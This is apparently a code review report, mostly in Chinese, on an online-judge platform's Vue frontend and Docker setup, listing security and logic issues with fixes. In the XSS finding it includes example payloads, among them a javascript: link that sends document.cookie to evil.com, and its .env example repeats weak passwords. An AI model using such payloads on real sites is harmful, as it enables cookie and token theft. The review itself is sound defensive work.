---
harness:
  doc_id: "docs/reviews/review-oj-platform-2026-07-27"
  status: "new"
  version: 1
  task_id: "T010-T011"
  review_seq: 1
  review_status: "new"

  reviewed_files:
    - path: "oj-frontend/package.json"
      lines_added: 29
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/vite.config.ts"
      lines_added: 27
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/tsconfig.json"
      lines_added: 24
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/index.html"
      lines_added: 13
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/main.ts"
      lines_added: 12
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/App.vue"
      lines_added: 6
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/router/index.ts"
      lines_added: 96
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/store/user.ts"
      lines_added: 64
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/utils/request.ts"
      lines_added: 73
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/utils/websocket.ts"
      lines_added: 109
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/components/Layout.vue"
      lines_added: 235
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/styles/global.css"
      lines_added: 160
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/api/user.ts"
      lines_added: 111
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/Home.vue"
      lines_added: 289
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/Login.vue"
      lines_added: 112
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/Register.vue"
      lines_added: 136
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/PersonalCenter.vue"
      lines_added: 251
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/api/problem.ts"
      lines_added: 110
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/components/MonacoEditor.vue"
      lines_added: 87
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/components/JudgeResultPanel.vue"
      lines_added: 145
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/components/TagTree.vue"
      lines_added: 119
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/components/SearchBar.vue"
      lines_added: 80
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/components/ProblemTable.vue"
      lines_added: 129
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/ProblemList.vue"
      lines_added: 178
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/ProblemDetail.vue"
      lines_added: 321
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/api/search.ts"
      lines_added: 32
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/api/leaderboard.ts"
      lines_added: 21
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/ProblemListBrowse.vue"
      lines_added: 215
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/ProblemListDetail.vue"
      lines_added: 278
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/Leaderboard.vue"
      lines_added: 181
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/admin/ProblemManage.vue"
      lines_added: 345
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/admin/ProblemListManage.vue"
      lines_added: 188
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/admin/TagManage.vue"
      lines_added: 127
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/views/admin/UserManage.vue"
      lines_added: 174
      lines_deleted: 0
      status: "reviewed"
    - path: "oj-frontend/src/env.d.ts"
      lines_added: 8
      lines_deleted: 0
      status: "reviewed"
    - path: "docker/judge-java/Dockerfile"
      lines_added: 13
      lines_deleted: 0
      status: "reviewed"
    - path: "docker/judge-cpp/Dockerfile"
      lines_added: 15
      lines_deleted: 0
      status: "reviewed"
    - path: "docker/judge-python/Dockerfile"
      lines_added: 13
      lines_deleted: 0
      status: "reviewed"
    - path: "docker-compose.yml"
      lines_added: 114
      lines_deleted: 0
      status: "reviewed"

  issues:
    - id: "ISSUE-001"
      file: "oj-frontend/src/views/ProblemDetail.vue"
      line: 146
      severity: "critical"
      category: "security"
      description: "WebSocket 连接 URL 中将 JWT token 以查询参数形式传递：`${protocol}//${host}/ws/judge/${submissionId}?token=${userStore.token}`。token 出现在 URL query string 中会被反向代理、Nginx、CDN、浏览器历史记录等中间件的访问日志明文记录，导致 token 泄露风险。"
      suggestion: "改用以下方案之一：(1) WebSocket 连接建立后，客户端发送第一条消息携带 token 进行认证（推荐）；(2) 使用 Sec-WebSocket-Protocol 子协议头传递 token（不暴露在 URL 中）；(3) 在 WebSocket 连接握手阶段通过自定义 Header 认证。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-002"
      file: "docker-compose.yml"
      line: 9
      severity: "critical"
      category: "security"
      description: "docker-compose.yml 中所有中间件密码以明文硬编码：MySQL ROOT 密码 `root123`（第 9 行）、MySQL 应用密码 `hoj123`（第 12 行）、Redis 密码 `redis123`（第 50 行）、RabbitMQ 使用默认凭据 `guest/guest`（第 68-69 行）。这些凭据会被提交到 Git 仓库，导致安全泄露。"
      suggestion: "(1) 使用 `.env` 文件配合 `${VAR}` 变量替换引用所有密码；(.2) 在 `.gitignore` 中排除 `.env` 文件；(3) 提供 `.env.example` 模板文件（含空值或占位符）作为安全配置参考；(4) 生产环境改用 Docker Secrets 或 Vault。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-003"
      file: "oj-frontend/src/router/index.ts"
      line: 4
      severity: "critical"
      category: "security"
      description: "路由定义了 `meta.requireAuth` 和 `meta.requireAdmin` 元数据字段，但**完全缺失 router.beforeEach 导航守卫**来检查这些字段。未登录用户可以直接通过 URL 访问 `/profile` 或 `/admin/problems` 等受保护页面。虽然 API 层通过 401 拦截会阻止数据请求，但页面 UI 仍会渲染，且 API 检查依赖于异步请求响应，存在短暂的未授权内容曝光窗口。"
      suggestion: "在 router/index.ts 中添加 `router.beforeEach((to, from, next) => { ... })` 守卫：(1) 从 userStore 读取 isLoggedIn / isAdmin；(2) 如果 `to.meta.requireAuth` 且未登录，`next('/login')`；(3) 如果 `to.meta.requireAdmin` 且非管理员，`next('/')`；(4) 否则 `next()`。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-004"
      file: "oj-frontend/src/views/ProblemDetail.vue"
      line: 25
      severity: "high"
      category: "security"
      description: "题目描述/输入描述/输出描述/提示均使用 markdown-it 渲染并通过 `v-html` 直接插入 DOM（第 25-35 行）。虽然 markdown-it 初始化时设置了 `html: false`（阻止原始 HTML 标签），但 markdown-it 默认**不校验链接 URL 的协议**。恶意管理员或通过其他途径注入的攻击者可构造 `[click me](javascript:alert(document.cookie))` 这类 markdown 链接，渲染后生成 `<a href=\"javascript:alert(document.cookie)\">click me</a>`，点击即可触发 XSS，窃取其他用户的 token 或执行任意操作。"
      suggestion: "(1) 引入 DOMPurify 对 markdown-it 渲染后的 HTML 做二次清洗：`DOMPurify.sanitize(md.render(text))`，其默认配置会移除 `javascript:` 等危险协议；(2) 同时在 markdown-it 中禁用 `linkify: false`（当前已是默认值，保持）；(3) 对 admin 后台 ProblemManage.vue 中题目描述输入框增加前端校验提醒。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-005"
      file: "oj-frontend/src/utils/websocket.ts"
      line: 45
      severity: "high"
      category: "logic"
      description: "WebSocket `onerror` 和 `onclose` 事件均无条件触发 `tryReconnect()`。当 WebSocket 因认证失败（如 token 过期）被服务端拒绝时，`onerror` → `tryReconnect()` → 再次以原 token 重连 → 再次失败，形成无效重连循环。重连 5 次后静默停止，用户无任何感知——不知道判题结果推送已断开，也不会收到任何错误提示。"
      suggestion: "(1) 在 `onerror`/`onclose` 中获取 `event.code`（CloseEvent.code），对 1008（Policy Violation）/ 4000+（自定义认证失败码）等非临时性错误码不触发重连；(2) 添加 `onReconnectFailed` 回调通知上层组件（ProblemDetail）展示「连接已断开」提示并提供手动重连按钮；(3) 考虑在 token 刷新后自动重试。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-006"
      file: "docker-compose.yml"
      line: 34
      severity: "high"
      category: "security"
      description: "Nacos 认证被显式禁用：`NACOS_AUTH_ENABLE: \"false\"`（第 34 行）。Nacos 作为配置中心和服务注册中心，包含所有微服务的配置信息（可能含数据库连接串、密钥等敏感配置），无认证保护意味着任何人只要能访问 8848 端口即可读取/修改服务配置。"
      suggestion: "(1) 设置 `NACOS_AUTH_ENABLE=true`；(2) 配置 `NACOS_AUTH_TOKEN` 或使用 Nacos 内置认证；(3) 如仅用于开发环境，添加注释说明并确保生产部署时开启。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-007"
      file: "docker-compose.yml"
      line: 90
      severity: "medium"
      category: "security"
      description: "Elasticsearch 安全功能被禁用：`xpack.security.enabled=false`（第 90 行），且 9200/9300 端口对外暴露。无认证的 ES 允许任意访问者读写索引数据，搜索数据可能被篡改或窃取。端口 9300（ES 节点间通信）在单节点模式下无需暴露。"
      suggestion: "(1) 开发环境可保留当前配置但添加注释标记为 dev-only；(2) 生产环境设置 `xpack.security.enabled=true` 并配置内置用户密码；(3) 移除 `9300:9300` 端口映射（单节点模式不需要）。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-008"
      file: "docker-compose.yml"
      line: 68
      severity: "medium"
      category: "security"
      description: "RabbitMQ 使用默认凭据 `guest/guest`（第 68-69 行）。guest 账户默认仅限 localhost 访问，但通过端口映射对外暴露后，攻击者只要可访问 15672 管理界面即可使用默认凭据登录，查看/操作所有消息队列。"
      suggestion: "设置 `RABBITMQ_DEFAULT_USER` 和 `RABBITMQ_DEFAULT_PASS` 为非默认值，并引用 `.env` 中的环境变量。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-009"
      file: "oj-frontend/src/views/ProblemDetail.vue"
      line: 150
      severity: "medium"
      category: "logic"
      description: "WebSocket 消息回调中通过 `data !== 'PONG'` 判断是否为业务消息（第 150 行）。这是一个字符串比较而非结构化判断——如果后端发送的判题结果恰好是字符串 `'PONG'` 或心跳消息格式改变，判题结果将被错误丢弃。应通过消息结构（如 `data.type === 'heartbeat'` 或 `typeof data === 'object'`）区分心跳与业务消息。"
      suggestion: "约定 WebSocket 消息体为 JSON 格式，包含 `type` 字段（如 `{ type: 'judge_result', data: {...} }` 和 `{ type: 'heartbeat' }`），通过结构化字段区分而非字符串相等比较。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-010"
      file: "oj-frontend/src/store/user.ts"
      line: 14
      severity: "medium"
      category: "security"
      description: "JWT token 存储在 `localStorage`（第 14 行）。localStorage 对所有同源 JS 可读，一旦发生 XSS 攻击（如 ISSUE-004 中的 markdown XSS），攻击者可立即读取 token 并冒充用户身份。相比之下，httpOnly cookie 对 JS 不可读，能有效缓解 XSS 后的 token 窃取。"
      suggestion: "这是一个架构层面的已知权衡（SPA + JWT 常见做法），短期内可接受。建议：(1) 优先修复 ISSUE-004 消除 XSS 入口；(2) 中长期考虑 token 存储改用 httpOnly cookie（需后端配合设置 Set-Cookie），或在 token 之外增加 refresh token rotation 机制。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-011"
      file: "oj-frontend/src/router/index.ts"
      line: 49
      severity: "low"
      category: "logic"
      description: "搜索路由 `/search` 与题目列表路由 `/problems` 指向相同的组件 `@/views/ProblemList.vue`（第 50 行）。虽然 ProblemList 通过 `route.query.keyword` 读取搜索关键词可以正常工作，但 URL 路径不同却渲染相同组件，可能造成用户困惑（URL 从 `/search` 跳转为 `/problems?keyword=xxx` 的行为不一致）。此外 Layout.vue 头部搜索 `handleSearch()` 直接跳转到 `/problems?keyword=` 而非 `/search?keyword=`，使 `/search` 路由实际上从未被使用。"
      suggestion: "(1) 让 `/search` 路由定义更明确——如果搜索是独立页面，创建 SearchPage.vue 组件；如果搜索复用 ProblemList，统一所有搜索入口跳转到 `/problems?keyword=xxx` 并移除 `/search` 路由；(2) Layout.vue 的搜索处理改用统一的导航目标。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-012"
      file: "oj-frontend/src/views/Home.vue"
      line: 168
      severity: "low"
      category: "style"
      description: "Home.vue 页面多处使用了空 catch 块（第 168-170 行），错误被静默吞没。多个其他组件（PersonalCenter, ProblemList, TagTree, ProblemListBrowse, Leaderboard 等）同样存在此模式。用户看到的将是空白列表而非错误提示，不利于问题排查和用户体验。"
      suggestion: "统一错误处理策略：(1) 全局 axios 响应拦截器已处理 401 和非 200，但网络错误（超时、服务不可用）在 catch 中应至少显示一条 toast 提示；(2) 抽取 `useAsyncData` 或 `useRequest` composable 统一管理 loading/error 状态。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-013"
      file: "oj-frontend/vite.config.ts"
      line: 19
      severity: "low"
      category: "security"
      description: "Vite 开发服务器 proxy 配置中，`/api` 代理未启用 WebSocket（`ws: false`），而 `/ws` 代理启用了 WebSocket（`ws: true`）。这是正确的配置分离。但 `/api` 代理同时会将所有 `/api` 前缀的请求（包括非 API 调用如静态资源）转发到后端 localhost:8080，可能意外暴露内网服务。"
      suggestion: "生产环境使用 Nginx 反向代理替代 Vite proxy。当前开发环境配置可接受，但建议在代理中添加 `rewrite` 规则精确匹配 `/api/**` 模式，并考虑添加 `configure` 钩子记录代理请求日志以便调试。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

    - id: "ISSUE-014"
      file: "oj-frontend/src/components/Layout.vue"
      line: 24
      severity: "low"
      category: "style"
      description: "Layout.vue 第 24 行 `v-if=\"!userStore.isLoggedIn\"` — 登录/注册按钮各自独立 `v-if` 判断，可以用 `v-if/v-else` 组合或 `template` 包裹减少重复判断。当前写法功能正确但略显冗余。"
      suggestion: "将两个按钮包裹在 `<template v-if=\"!userStore.isLoggedIn\">` 中，减少重复的条件求值。"
      status: "open"
      found_in_round: 1
      fixed_in_round: 0
      fixed_in_commit: ""
      fixed_by: ""
      reviewer_confirmed: false
      reopened_as: ""
      reopen_of: ""

  reopen_chain: []
---
# 代码审查报告：前端SPA (T010) + Docker集成 (T011)

> 审查日期：2026-07-27 | 审查范围：oj-platform B06 最后一批 | 审查者：CR Expert

---

## 一、审查概要

| 项目 | 数值 |
|------|------|
| 审查范围 | T010-01 ~ T010-05 + T011-01 ~ T011-02，共 7 个 step |
| 审查文件数 | 38（新增） |
| 代码总行数 | ~4,700 行 |
| 发现问题数 | 14 |
| Blocker（critical） | 3 |
| High | 3 |
| Medium | 4 |
| Low | 4 |

## 二、总体评价

前端 SPA 架构完整，使用 Vite+Vue3+TS+NaiveUI 技术栈，组件拆分合理（Layout/ProblemTable/SearchBar/TagTree/JudgeResultPanel/MonacoEditor 6个公共组件），4 个 API 模块覆盖了用户/题目/搜索/排行榜接口，14 条路由覆盖全部规划页面。Docker 镜像均使用非 root 用户，docker-compose 覆盖了 5 个中间件服务。

**主要风险集中在安全领域**：WebSocket 认证 token 泄露、路由守卫缺失、密码硬编码是需要立即修复的三大 Blocker。XSS 防御（markdown-it 链接协议校验缺失）和 WebSocket 重连逻辑完善是高优先级问题。

---

## 三、逐 Issues 详细分析

### BLOCKER 级（必须修复才能合入）

#### ISSUE-001 [critical] WebSocket URL 中 token 泄露

**位置**：`oj-frontend/src/views/ProblemDetail.vue:146`

当前代码：
```typescript
const wsUrl = `${protocol}//${host}/ws/judge/${submissionId}?token=${userStore.token}`;
```

将 JWT token 置于 URL query string 存在以下泄露途径：
- Nginx/Vite proxy 等反向代理的 access log 会记录完整请求 URL
- 浏览器历史记录保存完整 URL
- 如果后端 WebSocket 服务器有请求日志，token 会明文出现在日志文件中
- 通过 Referer 头可能泄露到第三方

**修复方案**（推荐方案 1）：
1. WebSocket 连接建立后首条消息发送 `{ type: "auth", token: "xxx" }`，服务端校验通过后才允许订阅判题结果。
2. 在 `websocket.ts` 的 `doConnect` 成功回调后自动发送认证消息。

---

#### ISSUE-002 [critical] docker-compose.yml 硬编码密码

**位置**：`docker-compose.yml:9,12,50,68-69`

所有中间件凭据以明文硬编码，提交到 Git 后将永久保留在仓库历史中。

**修复方案**：
1. 创建 `.env` 文件（添加到 `.gitignore`）：
   ```
   MYSQL_ROOT_PASSWORD=root123
   MYSQL_PASSWORD=hoj123
   REDIS_PASSWORD=redis123
   RABBITMQ_USER=oj_user
   RABBITMQ_PASS=oj_pass_123
   ```
2. docker-compose.yml 引用变量：
   ```yaml
   environment:
     MYSQL_ROOT_PASSWORD: ${MYSQL_ROOT_PASSWORD}
   ```
3. 创建 `.env.example` 模板文件（不含真实密码）作为团队参考。

---

#### ISSUE-003 [critical] 路由导航守卫缺失

**位置**：`oj-frontend/src/router/index.ts:4`

路由配置定义了 `meta.requireAuth` 和 `meta.requireAdmin`，但未实现 `router.beforeEach` 守卫。任何用户可直接通过浏览器地址栏访问 `/admin/problems`。

**修复方案**（在 `router/index.ts` 末尾，`export default router` 之前插入）：
```typescript
import { useUserStore } from '@/store/user';

router.beforeEach((to, _from, next) => {
  const userStore = useUserStore();
  if (to.meta.requireAuth && !userStore.isLoggedIn) {
    next({ path: '/login', query: { redirect: to.fullPath } });
    return;
  }
  if (to.meta.requireAdmin && !userStore.isAdmin) {
    next('/');
    return;
  }
  next();
});
```

注意事项：
- Pinia store 在 `router.beforeEach` 中调用是安全的（`useUserStore()` 必须在 `app.use(pinia)` 之后调用，但路由守卫在运行时执行，此时 pinia 已安装）。
- 如果存在时序问题（setup 期间 pinia 未初始化），可在 `main.ts` 中延迟注册守卫：`app.use(router); router.beforeEach(...)`。

---

### HIGH 级（必须修复，但不阻塞演示）

#### ISSUE-004 [high] markdown-it 链接协议 XSS

**位置**：`oj-frontend/src/views/ProblemDetail.vue:25,115-117`

markdown-it 配置了 `html: false`（阻止原始 HTML），但**不校验 markdown 链接的 URL 协议**。攻击者可通过以下方式注入 XSS：

```markdown
[点我查看答案](javascript:fetch('https://evil.com/steal?c='+document.cookie))
```

渲染后生成 `<a href="javascript:...">` 标签，用户点击即执行 JS。

**攻击面**：
- 后台管理员（或入侵管理员账号的攻击者）创建/编辑题目时在描述中插入恶意 markdown
- 所有查看该题目的用户点击链接后 token 被窃取

**修复方案**：
1. 安装 DOMPurify：`npm install dompurify @types/dompurify`
2. 修改渲染函数：
   ```typescript
   import DOMPurify from 'dompurify';
   
   function renderMarkdown(text: string) {
     const rawHtml = md.render(text || '');
     return DOMPurify.sanitize(rawHtml, {
       ALLOWED_URI_REGEXP: /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp):|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i,
     });
   }
   ```
   DOMPurify 默认配置会移除 `javascript:`、`data:` 等危险协议链接。

---

#### ISSUE-005 [high] WebSocket 重连逻辑不区分错误类型

**位置**：`oj-frontend/src/utils/websocket.ts:45-48`

当前 `onerror` 和 `onclose` 均无条件触发重连。实际场景中：
- **应重连**：网络闪断（CloseEvent code 1006）、服务端临时不可用
- **不应重连**：认证失败（token 过期返回 4001 等自定义码）、权限不足（1008 Policy Violation）
- 重连 5 次失败后静默停止，用户无感知

**修复方案**：
1. 在 `onclose` 中检查 `CloseEvent.code`：
   ```typescript
   this.ws.onclose = (event: CloseEvent) => {
     this.stopHeartbeat();
     if (event.code !== 1008 && event.code < 4000) {
       this.tryReconnect();
     } else if (this.onReconnectFailed) {
       this.onReconnectFailed('auth_failed');
     }
   };
   ```
2. 添加 `onReconnectFailed` 回调接口，供 ProblemDetail 展示用户提示。
3. 在 `tryReconnect` 超限时调用 `onReconnectFailed('max_retries')`。

---

#### ISSUE-006 [high] Nacos 认证禁用

**位置**：`docker-compose.yml:34`

Nacos 承载所有微服务的配置（数据库连接串、Redis 密码、RabbitMQ 凭据等），无认证状态下任何人可读取所有配置。虽然 docker-compose 通常用于开发环境，但控制台未标注此为 dev-only 配置。

**修复方案**：
- 开发环境：保留当前配置但添加注释 `# DEV ONLY - enable auth in production`
- 生产环境：设置 `NACOS_AUTH_ENABLE=true` 并配置 `NACOS_AUTH_TOKEN`

---

### MEDIUM 级

#### ISSUE-007 [medium] Elasticsearch 安全禁用 + 多余端口暴露

ES 安全功能禁用且 9200/9300 均对外暴露。9300 端口在单节点模式下无需对外。

#### ISSUE-008 [medium] RabbitMQ 默认凭据

guest/guest 凭据在暴露 15672 端口后可通过管理界面操作所有队列。

#### ISSUE-009 [medium] WebSocket 心跳与业务消息区分方式脆弱

`data !== 'PONG'` 字符串比较区分心跳与业务消息，缺乏结构化约定。

#### ISSUE-010 [medium] Token 存储在 localStorage 易受 XSS 窃取

SPA 常见做法，但需配合 XSS 防御（ISSUE-004）和可能的 httpOnly cookie 方案。

### LOW 级

#### ISSUE-011 [low] /search 路由使用率存疑

Layout.vue 搜索跳转到 `/problems?keyword=` 而非 `/search`，使 `/search` 路由从未被使用。

#### ISSUE-012 [low] 统一错误处理缺失

多个组件的 catch 块静默吞没错误，缺乏用户提示。

#### ISSUE-013 [low] Vite proxy 安全加固建议

开发环境 proxy 配置可接受，建议生产使用 Nginx。

#### ISSUE-014 [low] Layout.vue 重复条件判断

登录/注册按钮的独立 `v-if` 可合并为 `<template v-if>` 包裹。

---

## 四、正面检查清单（已通过）

以下方面审查未发现问题，予以确认通过：

| 检查项 | 状态 |
|--------|:--:|
| Vite proxy 配置 `/api` → 8080, `/ws` → 8200 | OK |
| tsconfig.json strict=true | OK |
| Monaco Editor 集成：语言切换 java/cpp/python、vs-dark 主题、v-model 双向绑定 | OK |
| Axios 请求拦截器：JWT Bearer token 自动附加 | OK |
| Axios 响应拦截器：401 跳转 /login + userStore.logout() | OK |
| Pinia store：isLoggedIn/isAdmin getters、login/logout actions | OK |
| 路由懒加载（所有 14 条路由均使用动态 import） | OK |
| JudgeResultPanel：pending/running 状态 spinner、6 种结果状态彩色标签 | OK |
| TagTree：按 category 分组展开、复选框联动 | OK |
| ProblemTable：passCount/submitCount/createTime 列排序 | OK |
| Login/Register 表单验证：用户名 3-20、密码 6-20、确认密码一致性 | OK |
| 管理后台 CRUD：创建/编辑 Dialog、删除确认弹窗、分页 | OK |
| Docker 镜像：Java(openjdk:17-slim)/C++(gcc:11)/Python(python:3.10-slim) 指定版本号 | OK |
| Docker 镜像：全部使用非 root 用户 `USER nobody` | OK |
| docker-compose：healthcheck 依赖检查（MySQL/Nacos 依赖链） | OK |
| docker-compose：数据卷持久化（mysql/nacos/redis/rabbitmq/es） | OK |
| docker-compose：桥接网络 oj-net | OK |
| WebSocket：心跳保活 15s 间隔 | OK |
| WebSocket：disconnect 清理 timer + 移除事件监听 | OK |
| 组件销毁时 WebSocket 断开（onBeforeUnmount） | OK |
| env.d.ts：Vue SFC + naive-ui + @vicons 类型声明 | OK |
| global.css：CSS 变量体系完整（颜色/字体/圆角/阴影） | OK |
| package.json：依赖版本锁定（^ 范围合理） | OK |
| index.html：lang="zh-CN"、viewport 设置正确 | OK |

---

## 五、审查结论

**审查状态：不通过（3 个 Blocker 未解决）**

必须修复 ISSUE-001（WS token 泄露）、ISSUE-002（密码硬编码）、ISSUE-003（路由守卫缺失）后方可合入。

ISSUE-004（markdown XSS）、ISSUE-005（WS 重连逻辑）、ISSUE-006（Nacos 认证）建议在合入前修复，至少标记为已知风险并加入 backlog。

前端整体代码质量良好，组件拆分合理，类型使用规范。Docker 配置整体符合安全基线要求。修复以上问题后，本批次可视为通过审查。
